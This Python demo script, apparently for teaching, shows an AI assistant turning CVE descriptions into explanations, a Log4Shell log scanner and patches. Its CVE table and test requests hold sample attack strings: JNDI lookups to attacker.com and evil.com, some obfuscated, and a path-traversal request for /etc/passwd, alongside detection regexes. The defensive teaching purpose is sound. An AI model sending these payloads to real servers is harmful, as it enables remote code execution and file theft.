"""
CREATIVE DEMO 2: CVE Analyzer → Detection Script → Patch
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
BEFORE GenAI: Security researchers spent weeks reverse-engineering vulnerabilities,
              writing PoC exploits, and developing patches. Required deep expertise.
AFTER GenAI : Give Claude a CVE → get explanation + detection + patch in minutes.

THE WOW MOMENT: Real CVE numbers, real vulnerability logic, real detection scripts —
all generated from a natural language description. Students realize they can now
understand and work with vulnerabilities they'd never have had time to study.

LIVE DEMO STEPS:
  Step 1: Run this — shows the CVE data (deliberately incomplete/technical)
  Step 2: Paste CVE description into Claude Code with Prompt A
  Step 3: Ask Claude Code with Prompt B — generates detection script
  Step 4: Ask Claude Code with Prompt C — generates the hardened code

PROMPTS TO USE:
  A: "Explain CVE-2021-44228 (Log4Shell) as if to a first-year CS student.
      What is JNDI? What makes this exploitable? Show the exact attack payload."

  B: "Write a Python script that scans web server logs for Log4Shell exploit
      attempts. Flag any request containing JNDI lookup patterns."

  C: "I have a Java app using Log4j 2.14.1. Write the exact configuration
      changes and dependency update to fully remediate Log4Shell."
"""

# ── CVE DATABASE (simplified) ──────────────────────────────────────────────────
# Real CVE metadata — feed this to Claude for analysis

CVES = {
    "CVE-2021-44228": {
        "name": "Log4Shell",
        "cvss": 10.0,
        "affected": "Apache Log4j 2.0-beta9 to 2.14.1",
        "description": (
            "JNDI features used in configuration, log messages, and parameters "
            "do not protect against attacker controlled LDAP and other JNDI "
            "related endpoints. An attacker who can control log messages or "
            "log message parameters can execute arbitrary code loaded from "
            "LDAP servers when message lookup substitution is enabled."
        ),
        "attack_payload": "${jndi:ldap://attacker.com/exploit}",
        "affected_versions": ["2.0-beta9", "2.0", "2.1", "2.2", "2.3",
                               "2.4", "2.5", "2.6", "2.7", "2.8", "2.9",
                               "2.10", "2.11", "2.12", "2.13", "2.14.1"],
        "fix_version": "2.15.0",
        "lesson": "User input flowed into a logging call → RCE",
    },

    "CVE-2014-0160": {
        "name": "Heartbleed",
        "cvss": 7.5,
        "affected": "OpenSSL 1.0.1 through 1.0.1f",
        "description": (
            "The TLS and DTLS implementations in OpenSSL do not properly handle "
            "Heartbeat Extension packets. A remote attacker can obtain sensitive "
            "information from process memory via crafted packets that trigger a "
            "buffer over-read — allowing reading up to 64KB of server memory per request."
        ),
        "attack_payload": "Malformed heartbeat: claimed_length=65535, actual_length=1",
        "lesson": "Missing bounds check on user-supplied length field → memory leak",
    },

    "CVE-2017-0144": {
        "name": "EternalBlue (MS17-010)",
        "cvss": 9.3,
        "affected": "Windows SMBv1",
        "description": (
            "The SMBv1 server in Microsoft Windows allows remote attackers to "
            "execute arbitrary code via crafted packets — used by WannaCry ransomware "
            "to spread across networks automatically without user interaction."
        ),
        "attack_payload": "Crafted SMB transaction2 request with malformed SetupCount",
        "lesson": "Integer overflow in SMB parsing → heap overflow → RCE",
    },

    "CVE-2021-41773": {
        "name": "Apache Path Traversal",
        "cvss": 7.5,
        "affected": "Apache HTTP Server 2.4.49",
        "description": (
            "A flaw in path normalization in Apache HTTP Server 2.4.49 allows "
            "an attacker to map URLs to files outside the document root. "
            "If CGI scripts are enabled, remote code execution is possible."
        ),
        "attack_payload": "GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1",
        "lesson": "Incomplete URL decoding → directory traversal",
    },
}


def display_cve(cve_id: str):
    cve = CVES.get(cve_id)
    if not cve:
        print(f"CVE {cve_id} not in local database")
        return

    print(f"\n{'='*65}")
    print(f"  {cve_id} — {cve['name']}")
    print(f"{'='*65}")
    print(f"  CVSS Score  : {cve['cvss']} / 10.0  {'🔴 CRITICAL' if cve['cvss']>=9 else '🟠 HIGH' if cve['cvss']>=7 else '🟡 MEDIUM'}")
    print(f"  Affected    : {cve['affected']}")
    print(f"\n  Description :\n  {cve['description']}")
    print(f"\n  Attack      : {cve['attack_payload']}")
    print(f"  Root Cause  : {cve['lesson']}")


def demo_log4shell_detection():
    """
    What a Log4Shell detection script looks like.
    Claude Code generates this from the CVE description.
    """
    print("\n" + "="*65)
    print("  LOG4SHELL DETECTION (what Claude Code generates)")
    print("="*65)

    import re

    # Real-world Log4Shell payloads seen in the wild
    ATTACK_PATTERNS = [
        r'\$\{jndi:',           # basic JNDI lookup
        r'\$\{.*jndi:',         # obfuscated
        r'\$\{j\$\{.*\}ndi:',   # nested obfuscation
        r'\$\{lower:j\}',       # case-manipulation bypass
        r'%24%7Bjndi',          # URL-encoded
        r'\$\{::-j\}\$\{::-n\}', # double-colon bypass
    ]
    combined = re.compile('|'.join(ATTACK_PATTERNS), re.IGNORECASE)

    test_requests = [
        "GET /search?q=hello HTTP/1.1",
        "GET /search?q=${jndi:ldap://evil.com/x} HTTP/1.1",
        "User-Agent: ${jndi:ldap://169.254.169.254/latest}",
        "GET /api?name=${${lower:j}${lower:n}di:ldap://attacker.com/} HTTP/1.1",
        "X-Api-Version: ${${::-j}${::-n}${::-d}${::-i}:rmi://attacker.com:1099/obj}",
        "Accept: text/html,application/xml",
    ]

    print(f"\n  Scanning {len(test_requests)} simulated HTTP requests:\n")
    for req in test_requests:
        match = combined.search(req)
        flag = "🚨 LOG4SHELL ATTEMPT" if match else "✓"
        display = req[:65] + "..." if len(req) > 65 else req
        print(f"  {flag}  {display}")


if __name__ == "__main__":
    print("CVE ANALYZER — AI-Powered Vulnerability Intelligence")
    print("(Before GenAI: Security researchers. After: Any engineer with Claude)\n")

    for cve_id in CVES:
        display_cve(cve_id)

    demo_log4shell_detection()

    print("\n\n>>> THE PROMPTS that make this magic:")
    print("""
  PROMPT A — UNDERSTAND:
  "I'm a student. Explain CVE-2021-44228 Log4Shell from first principles.
   What is JNDI? What is LDAP? Why does a logging library make network calls?
   Draw me the attack flow step by step."

  PROMPT B — DETECT:
  "Write a Python log scanner for Log4Shell. Cover URL-encoding and
   case-manipulation bypass patterns. Show which line in the log triggered it."

  PROMPT C — PATCH:
  "I have pom.xml with log4j-core 2.14.1. Give me the exact fix:
   the dependency change, the JVM flags for older systems, and
   a one-liner to check if any running JVM is still vulnerable."

  PROMPT D — GENERALIZE:
  "What class of vulnerability is Log4Shell? Give me 3 other famous CVEs
   from the same root cause category and what they had in common."
""")
    print("BEFORE GenAI: Understanding + detection + patch = days of expert work")
    print("AFTER GenAI : All three in one 10-minute demo session")
